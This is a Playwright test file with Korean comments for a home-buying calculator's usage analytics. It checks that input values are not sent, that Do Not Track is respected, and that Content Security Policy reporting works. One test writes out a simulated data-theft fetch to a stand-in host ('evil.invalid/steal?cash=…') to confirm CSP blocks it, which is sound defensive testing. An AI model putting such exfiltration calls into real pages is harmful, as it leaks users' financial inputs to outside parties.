import { expect, test, type Page } from '@playwright/test';

/** 보낸 집계를 모은다 (sendBeacon 대신 fetch로 보내게 해서 가로챈다) */
async function collect(page: Page) {
  const sent: Array<{ kind: string; page: string; label: string }> = [];
  await page.addInitScript(() => {
    Object.defineProperty(navigator, 'sendBeacon', { value: undefined, configurable: true });
    if (!localStorage.getItem('homeready.calculator.v2')) localStorage.setItem('homeready.calculator.v2', '{}');
  });
  await page.route('**/api/usage', (r) => {
    sent.push(JSON.parse(r.request().postData() ?? '{}'));
    return r.fulfill({ status: 204 });
  });
  return sent;
}

test('사용 집계: 화면과 고른 도구 이름만 보내고 입력값은 보내지 않는다', async ({ page }) => {
  const sent = await collect(page);
  await page.goto('/');
  await page.locator('[data-ready]').waitFor({ state: 'attached' });
  await page.locator('#price').fill('77777');
  await page.getByLabel('도구 묶음').getByRole('button', { name: '대출' }).click();
  await page.getByRole('tab', { name: '정책대출' }).click();
  await expect.poll(() => sent.some((x) => x.kind === 'view' && x.label === 'tab:policy')).toBe(true);
  expect(sent).toContainEqual({ kind: 'view', page: '/', label: 'page' });
  // 처음 열린 탭은 세지 않는다
  expect(sent.filter((x) => x.label === 'tab:levers')).toHaveLength(0);
  expect(JSON.stringify(sent)).not.toContain('77777');
});

test('사용 집계: 브라우저가 추적 거부면 보내지 않는다', async ({ page }) => {
  const sent = await collect(page);
  await page.addInitScript(() => Object.defineProperty(navigator, 'doNotTrack', { get: () => '1' }));
  await page.goto('/');
  await page.locator('[data-ready]').waitFor({ state: 'attached' });
  await page.getByLabel('도구 묶음').getByRole('button', { name: '대출' }).click();
  await page.waitForTimeout(300);
  expect(sent).toEqual([]);
});

test('사용 집계 API: DB가 없으면 받기만 하고, 합계 보기는 토큰 없이 404', async ({ request }) => {
  const r = await request.post('/api/usage', { data: { kind: 'view', page: '/', label: 'page' } });
  expect(r.status()).toBe(204);
  expect((await request.get('/api/usage')).status()).toBe(404);
});

test('보안 규칙(CSP): 우리 화면은 걸리지 않고, 모르는 곳을 부르면 호스트만 집계에 남긴다', async ({ page }) => {
  const sent = await collect(page);
  for (const path of ['/map', '/decide', '/login', '/']) {
    await page.goto(path);
    await page.waitForTimeout(400);
  }
  await page.locator('[data-ready]').waitFor({ state: 'attached' });
  expect(sent.filter((x) => x.label.startsWith('csp:'))).toEqual([]);
  await page.route('https://evil.invalid/**', (r) => r.abort()); // 실제로 나가지 않게
  await page.evaluate(() => fetch('https://evil.invalid/steal?cash=77777').catch(() => {}));
  await expect.poll(() => sent.filter((x) => x.label.startsWith('csp:'))).toEqual([{ kind: 'error', page: '/', label: 'csp: connect-src evil.invalid' }]);
});
